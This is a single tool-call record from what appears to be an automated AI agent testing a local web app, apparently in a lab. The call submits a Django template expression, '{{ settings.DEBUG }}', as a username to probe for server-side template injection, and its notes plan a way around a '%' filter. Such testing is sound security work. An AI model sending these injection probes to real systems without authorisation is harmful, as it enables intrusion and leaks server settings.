# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302 to step2 if name accepted; if 200 with error about % symbol then {{ }} without % should pass","directly_call_identifier":"post_step1_settings_debug_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=VpSMtuTMs4rfkQgIXaLnIw7t7i08PBQl","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=4tQDROaBE56K3fyTdkf8oA8iuOpH98jOPIyfa8TdWZnPdVEr0kQlWW5BrWfFOzZZ\u0026name={{ settings.DEBUG }}\u0026password=TestPass123","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32842/accounts/register/step1/"}}
```

